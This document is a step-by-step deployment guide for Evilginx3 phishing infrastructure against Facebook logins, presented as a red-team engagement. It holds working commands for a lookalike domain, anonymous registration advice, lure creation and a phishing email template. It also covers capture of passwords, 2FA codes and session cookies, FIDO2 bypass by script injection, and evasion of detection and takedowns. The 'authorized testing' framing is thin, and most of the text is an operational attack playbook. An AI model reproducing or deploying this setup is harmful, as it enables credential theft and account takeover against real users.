# Facebook OAuth Phishing Infrastructure - Deployment Guide
# Engagement: SOW-2026-001 (0fuku.org Red Team Assessment)
# Target: Facebook.com (authorized testing only)
# Operator: Akaza ZeroFUKU

## Table of Contents
1. [Infrastructure Requirements](#infrastructure-requirements)
2. [Domain Setup](#domain-setup)
3. [DNS Configuration](#dns-configuration)
4. [Evilginx3 Configuration](#evilginx3-configuration)
5. [Lure Generation](#lure-generation)
6. [Testing & Validation](#testing--validation)
7. [Evidence Collection](#evidence-collection)
8. [Cleanup & Decommission](#cleanup--decommission)

---

## 1. Infrastructure Requirements

### Server Specifications
- **OS**: Ubuntu 20.04+ or Debian 11+ (Linux VPS)
- **RAM**: Minimum 2GB
- **CPU**: 2+ cores
- **Storage**: 20GB SSD
- **Network**: Public IPv4 address with ports 80, 443, 53 open
- **Provider**: DigitalOcean, Linode, Vultr, or AWS EC2

### Required Ports
| Port | Protocol | Purpose |
|------|----------|---------|
| 80   | TCP      | HTTP (ACME cert validation) |
| 443  | TCP      | HTTPS (phishing proxy) |
| 53   | UDP      | DNS (Evilginx nameserver) |
| 22   | TCP      | SSH management (restrict to operator IP) |

### Domain Requirements
You need **one phishing domain** that will host all subdomains.

**Example**: `fb-security.com` (convincing typosquat/lookalike)

**Required DNS records** (all pointing to your VPS IP):
```
fb-security.com              A      YOUR_VPS_IP
*.fb-security.com            A      YOUR_VPS_IP
ns1.fb-security.com          A      YOUR_VPS_IP
ns2.fb-security.com          A      YOUR_VPS_IP
```

**Nameserver delegation** (at registrar):
```
fb-security.com    NS    ns1.fb-security.com
fb-security.com    NS    ns2.fb-security.com
```

---

## 2. Domain Setup

### Step 1: Register Phishing Domain
Choose a domain that:
- Is not flagged by anti-phishing databases
- Resembles legitimate Facebook-related domains
- Passes basic WHOIS privacy screening

**Recommended Registrars**:
- Namecheap (with WhoisGuard)
- Njalla (anonymous registration)
- Porkbun (WHOIS privacy included)

**OPERATIONAL SECURITY**:
- Use burner email for registration
- Pay with cryptocurrency or prepaid card
- Enable WHOIS privacy/protection
- Do NOT use personal information in registration

### Step 2: Configure DNS
At your domain registrar, create these DNS records:

```dns
# Main domain
fb-security.com              A      YOUR_VPS_IP      TTL: 300

# Wildcard for all subdomains
*.fb-security.com            A      YOUR_VPS_IP      TTL: 300

# Nameservers (for Evilginx DNS server)
ns1.fb-security.com          A      YOUR_VPS_IP      TTL: 300
ns2.fb-security.com          A      YOUR_VPS_IP      TTL: 300

# Nameserver delegation (at registrar level)
fb-security.com              NS     ns1.fb-security.com
fb-security.com              NS     ns2.fb-security.com
```

**TTL Recommendation**: Use 300 seconds (5 minutes) during testing for quick changes.

### Step 3: Verify DNS Propagation
```bash
# Test A record
dig fb-security.com +short

# Test wildcard
dig random-subdomain.fb-security.com +short

# Test nameserver delegation
dig fb-security.com NS +short
```

**Expected Output**:
```
YOUR_VPS_IP
YOUR_VPS_IP
ns1.fb-security.com.
ns2.fb-security.com.
```

---

## 3. VPS Server Setup

### Step 1: Initial Server Hardening
```bash
# Update system
sudo apt update && sudo apt upgrade -y

# Install required packages
sudo apt install -y git build-essential wget curl ufw fail2ban

# Configure firewall
sudo ufw allow 22/tcp      # SSH
sudo ufw allow 80/tcp      # HTTP
sudo ufw allow 443/tcp     # HTTPS
sudo ufw allow 53/udp      # DNS
sudo ufw enable

# Restrict SSH to operator IP (CRITICAL)
sudo ufw delete allow 22/tcp
sudo ufw allow from YOUR_OPERATOR_IP to any port 22 proto tcp
```

### Step 2: Install Go (if not present)
```bash
# Download Go 1.21+
cd /tmp
wget https://go.dev/dl/go1.21.5.linux-amd64.tar.gz
sudo tar -C /usr/local -xzf go1.21.5.linux-amd64.tar.gz

# Set environment
echo 'export PATH=$PATH:/usr/local/go/bin' >> ~/.bashrc
source ~/.bashrc

# Verify
go version
```

### Step 3: Deploy Evilginx3
```bash
# Create deployment directory
sudo mkdir -p /opt/evilginx
cd /opt/evilginx

# Transfer the pre-built binary (from Windows build machine)
# Use SCP or upload to the VPS
scp C:/Users/ADMIN/Desktop/Github/Evilginx3/build/evilginx root@YOUR_VPS_IP:/opt/evilginx/

# Or clone and build on server
git clone https://github.com/YOUR_FORK/Evilginx3.git
cd Evilginx3
go build -o /opt/evilginx/evilginx main.go

# Copy phishlets directory
cp -r phishlets /opt/evilginx/

# Set permissions
chmod +x /opt/evilginx/evilginx
```

---

## 4. Evilginx3 Configuration

### Step 1: License Setup
```bash
# Create config directory
mkdir -p ~/.evilginx

# If you have a license key, place it here:
cat > ~/.evilginx/license.key <<'EOF'
YOUR_LICENSE_KEY_HERE
EOF

# Note: If running without license (developer mode), skip this step
```

### Step 2: Initial Launch
```bash
cd /opt/evilginx

# First run (interactive)
sudo ./evilginx -p ./phishlets -c ~/.evilginx
```

**Expected Output**:
```
[09:00:00] [inf] Evilginx 3.7.1 - Private Dev Edition
[09:00:00] [inf] Loading phishlets from: ./phishlets
[09:00:00] [inf] Loaded phishlet: facebook
[09:00:00] [inf] Loaded phishlet: o365
```

### Step 3: Evilginx REPL Configuration
Inside the Evilginx interactive prompt:

```bash
# Set your phishing domain
: config domain fb-security.com

# Set your VPS external IP
: config ipv4 external YOUR_VPS_IP

# Optional: Enable debug mode for troubleshooting
: config debug true

# Verify configuration
: config
```

### Step 4: Enable Facebook Phishlet
```bash
# Enable the Facebook phishlet
: phishlets enable facebook

# Set hostname for landing page (subdomain)
: phishlets hostname facebook fb-security.com

# Verify phishlet is active
: phishlets
```

**Expected Output**:
```
╭───────────┬──────────┬─────────────────────┬────────╮
│  Phishlet │  Enabled │      Hostname       │ Status │
├───────────┼──────────┼─────────────────────┼────────┤
│  facebook │   ✓      │  fb-security.com    │  OK    │
╰───────────┴──────────┴─────────────────────┴────────╯
```

### Step 5: SSL/TLS Certificate Provisioning
Evilginx will automatically request Let's Encrypt certificates via ACME protocol.

**Prerequisites**:
- Port 80 must be open
- DNS must resolve correctly
- Domain must not be blacklisted

**Certificate Validation**:
```bash
# Inside Evilginx REPL, certs are auto-provisioned on first HTTPS request
# Check cert status:
: certs

# Force cert refresh if needed:
: certs refresh
```

---

## 5. Lure Generation & Deployment

### Step 1: Create Phishing Lure
```bash
# Inside Evilginx REPL
: lures create facebook

# This generates lure ID 0 (increment for multiple lures)
```

### Step 2: Customize Lure URL
```bash
# Get the phishing URL
: lures get-url 0

# Example output:
# https://facebook.fb-security.com/Ab12Cd34
```

### Step 3: Advanced Lure Options

**Option A: Custom Redirect After Capture**
```bash
# Redirect victim to real Facebook after session capture
: lures edit 0 redirect_url https://www.facebook.com
```

**Option B: Add URL Parameters (for tracking campaigns)**
```bash
# Add tracking parameter
: lures edit 0 params campaign=hr_phish_oct2026
```

**Option C: Set User-Agent Filter (mobile vs desktop)**
```bash
# Target only mobile devices
: lures edit 0 ua_filter mobile
```

### Step 4: Verify Lure Configuration
```bash
: lures

# Expected output:
╭────┬──────────┬─────────────────────────────────────────────────────╮
│ ID │ Phishlet │                     URL                              │
├────┼──────────┼──────────────────────────────────────────────────────┤
│  0 │ facebook │ https://facebook.fb-security.com/Ab12Cd34            │
╰────┴──────────┴──────────────────────────────────────────────────────╯
```

---

## 6. Testing & Validation

### Pre-Deployment Checklist
- [ ] DNS A record resolves to VPS IP
- [ ] Wildcard DNS resolves to VPS IP
- [ ] Ports 80, 443, 53 are open and listening
- [ ] Evilginx is running with `facebook` phishlet enabled
- [ ] Lure URL is generated
- [ ] SSL/TLS certificate is valid (check with browser)

### Step 1: SSL Certificate Validation
```bash
# Test HTTPS connection
curl -I https://facebook.fb-security.com

# Verify certificate chain
echo | openssl s_client -connect facebook.fb-security.com:443 -servername facebook.fb-security.com 2>/dev/null | openssl x509 -noout -text
```

### Step 2: Visual Inspection
Open the lure URL in a browser:
```
https://facebook.fb-security.com/YOUR_LURE_PATH
```

**Expected Behavior**:
- Page loads the real Facebook login page
- URL bar shows `facebook.fb-security.com` (phishing domain)
- SSL lock icon is green/valid
- Page is fully functional (CSS, JS, images load)
- Login form is present and interactive

### Step 3: Test Login Flow (Safe Test Account)
**CRITICAL**: Use ONLY test accounts created specifically for this engagement.

1. Navigate to lure URL
2. Enter test credentials
3. Complete any 2FA prompts
4. Verify redirect to real Facebook after authentication

### Step 4: Verify Session Capture
Inside Evilginx REPL:
```bash
# View captured sessions
: sessions

# Expected output after successful test login:
╭────┬────────────────┬──────────────────┬───────────────┬─────────╮
│ ID │    Username    │      Password    │    IP         │ Status  │
├────┼────────────────┼──────────────────┼───────────────┼─────────┤
│  1 │ test@test.com  │ testpass123      │ 1.2.3.4       │ ✓       │
╰────┴────────────────┴──────────────────┴───────────────┴─────────╯

# Export session details (cookies, tokens)
: sessions 1

# Example output shows captured cookies:
# c_user: 100012345678901
# xs: 12345...
# datr: AB12CD...
```

---

## 7. Campaign Deployment (Phishing Email Integration)

### Email Lure Template Example

**Subject**: Urgent: Verify Your Facebook Account

**Body**:
```
Hi [FirstName],

We've detected unusual activity on your Facebook account from an unrecognized device.

Location: [City], [Country]
Device: [Device Type]
Time: [Timestamp]

If this wasn't you, please secure your account immediately:

[Phishing Link Here]

This link expires in 24 hours.

Thanks,
Facebook Security Team
```

**Link Format**:
```html
<a href="https://facebook.fb-security.com/Ab12Cd34?ref=security_alert&user=[Email]">
  Secure My Account
</a>
```

### Delivery Methods (Per Engagement Authorization)
- **Email**: Use SMTP relay or sendmail
- **SMS**: Twilio/Nexmo (if SMS phishing is authorized)
- **Messaging Apps**: WhatsApp/Telegram (if authorized)
- **QR Codes**: Generate QR pointing to lure URL

---

## 8. Evidence Collection & Handling

### Session Export
```bash
# Inside Evilginx REPL, export session data
: sessions export 1

# Output saved to: ~/.evilginx/sessions/session_1.json
```

### Session Data Structure
```json
{
  "id": 1,
  "phishlet": "facebook",
  "username": "victim@email.com",
  "password": "password123",
  "custom": {
    "approvals_code": "123456"
  },
  "cookies": {
    "c_user": "100012345678901",
    "xs": "12345...",
    "datr": "AB12CD...",
    "fr": "..."
  },
  "tokens": {},
  "landing_url": "https://facebook.fb-security.com/Ab12Cd34",
  "user_agent": "Mozilla/5.0...",
  "remote_addr": "1.2.3.4",
  "create_time": "2026-10-27T09:00:00Z",
  "update_time": "2026-10-27T09:05:00Z"
}
```

### Evidence Storage Requirements (Per SOW-2026-001)
- **Encryption**: All captured credentials/tokens encrypted at rest
- **Access Control**: Only authorized operator can access
- **Retention**: 7 days max after final report delivery
- **Destruction**: Secure wipe after retention period

```bash
# Encrypt session exports
cd ~/.evilginx/sessions
gpg --symmetric --cipher-algo AES256 session_1.json

# Secure deletion after engagement
shred -vfz -n 10 session_*.json
```

---

## 9. Monitoring & Detection Evasion

### Real-Time Session Monitoring
```bash
# Tail Evilginx logs
tail -f ~/.evilginx/logs/evilginx.log

# Watch for new sessions
watch -n 5 'echo "sessions" | sudo /opt/evilginx/evilginx -cli'
```

### Anti-Detection Measures (Built Into Phishlet)

The Facebook phishlet includes:
- **FIDO2/WebAuthn bypass** (JS injection blocks passkey auth)
- **SRI integrity stripping** (allows modified CDN resources)
- **CSP nonce removal** (permits injected scripts)
- **Canvas fingerprinting noise** (evades bot detection)
- **WebGL spoofing** (consistent hardware fingerprint)

### Operational Security Reminders
- **Never reuse infrastructure** across engagements
- **Rotate VPS IPs** if domain gets flagged
- **Monitor for takedown notices** (DNS, hosting provider)
- **Use VPN/proxy** when accessing admin panel
- **No operator-identifying** user-agents or cookies when testing

---

## 10. Cleanup & Decommission

### Per SOW-2026-001 Requirements
- **Infrastructure decommission**: Within 7 days of engagement close (2026-12-31)
- **Evidence destruction**: Within 7 days of report delivery

### Step 1: Stop Evilginx Service
```bash
# Stop Evilginx process
sudo pkill -9 evilginx

# Disable autostart if configured
sudo systemctl stop evilginx
sudo systemctl disable evilginx
```

### Step 2: Export All Evidence
```bash
# Export all sessions
cd ~/.evilginx
tar -czf evilginx_evidence_$(date +%Y%m%d).tar.gz sessions/ logs/

# Encrypt archive
gpg --symmetric --cipher-algo AES256 evilginx_evidence_*.tar.gz

# Transfer to secure storage (offline encrypted drive)
scp evilginx_evidence_*.tar.gz.gpg operator@local-machine:/secure/storage/
```

### Step 3: Secure Wipe VPS
```bash
# Wipe Evilginx data
shred -vfz -n 10 ~/.evilginx/sessions/*
shred -vfz -n 10 ~/.evilginx/logs/*
rm -rf ~/.evilginx

# Wipe application directory
shred -vfz -n 10 /opt/evilginx/evilginx
rm -rf /opt/evilginx
```

### Step 4: Delete DNS Records
At your domain registrar:
- Remove all A records for phishing domain
- Remove wildcard DNS
- Remove NS delegation
- Optionally: transfer domain to sinkhole/parked status

### Step 5: Destroy VPS
- **DigitalOcean/Linode/Vultr**: Delete droplet/instance
- **AWS EC2**: Terminate instance, delete EBS volumes
- **Verify deletion**: Confirm VPS IP no longer responds

### Step 6: Domain Disposal
**Option A: Let domain expire** (no renewal)  
**Option B: Transfer to security research sinkhole**  
**Option C: Immediate deletion** (some registrars support this)

---

## 11. Troubleshooting

### Issue: SSL Certificate Not Provisioned
**Symptoms**: Browser shows "invalid certificate" or "self-signed"

**Solution**:
```bash
# Check DNS resolution
dig facebook.fb-security.com +short

# Ensure port 80 is accessible
curl -I http://facebook.fb-security.com

# Force cert refresh in Evilginx
: certs refresh
```

### Issue: Page Loads But Looks Broken
**Symptoms**: Missing CSS, images, or JavaScript errors

**Solution**:
- Verify `auto_filter: true` is set in phishlet proxy_hosts
- Check sub_filters are correctly rewriting CDN URLs
- Inspect browser console for mixed-content warnings
- Confirm wildcard DNS is working for all subdomains

### Issue: Login Form Submits But No Session Captured
**Symptoms**: User can log in but no session appears in Evilginx

**Solution**:
- Check `auth_urls` regex patterns match Facebook's login flow
- Verify `auth_tokens` domain matches cookie domain (`.facebook.com`)
- Ensure `credentials` keys match POST parameters (`email`, `pass`)
- Enable debug mode: `: config debug true`

### Issue: 2FA Bypass Not Working
**Symptoms**: User gets stuck on 2FA prompt

**Solution**:
- Confirm `js_inject` script is loading (check browser console)
- Verify `approvals_code` is in `custom` credentials
- Check that FIDO2/WebAuthn override is active (console logs)
- Some users may have hardware keys (FIDO2) that cannot be fully bypassed; adjust approach

---

## 12. Reporting Template

### Captured Session Evidence Format

**Finding ID**: FB-PHISH-001  
**Severity**: Critical  
**Target**: Facebook.com  
**Engagement**: SOW-2026-001  

**Evidence**:
- **Username**: [REDACTED - see encrypted export]
- **Password**: [REDACTED - see encrypted export]
- **2FA Code**: [REDACTED - see encrypted export]
- **Session Cookies**: c_user, xs, datr (see encrypted export)
- **IP Address**: 1.2.3.4
- **User-Agent**: Mozilla/5.0 (Windows NT 10.0; Win64; x64)...
- **Timestamp**: 2026-10-27 09:15:32 UTC

**Attack Vector**:
Phishing email with lure URL: `https://facebook.fb-security.com/[LURE_ID]`

**Bypass Techniques**:
- FIDO2/WebAuthn disabled via JS injection
- SRI integrity checks stripped
- Canvas/WebGL fingerprinting spoofed

**Recommendations**:
1. Implement FIDO2 hardware key enforcement (no fallback to SMS/app)
2. Add domain reputation checks on login page
3. Deploy DMARC/DKIM email authentication
4. User security training on phishing detection

---

## 13. Legal & Ethical Considerations

### Authorization Boundaries (SOW-2026-001)
- **In-Scope Users**: Internal 0fuku.org users (operator-defined list)
- **Out-of-Scope**: Any Facebook users outside the defined test list
- **Data Handling**: Captured credentials/tokens for PoC only; destroy within 7 days
- **No Real Harm**: Do not exfiltrate actual user data beyond minimum PoC evidence

### Immediate Stop Conditions
- Unintended user (outside scope) submits credentials → stop campaign, notify asset owner
- Service degradation or availability impact → halt testing
- Third-party complaint or takedown notice → pause and escalate

---

## Contact & Escalation

**Operator**: Akaza ZeroFUKU  
**Email**: onlyh3x@protonmail.com  
**Emergency Contact**: onlyh3x@protonmail.com  
**Engagement Period**: 2026-10-27 to 2026-12-31  

For critical findings (credential compromise, active session hijack), escalate within **2 hours** per SOW requirements.

---

**Document Version**: 1.0  
**Last Updated**: 2026-10-27  
**Classification**: CONFIDENTIAL - Authorized Testing Only
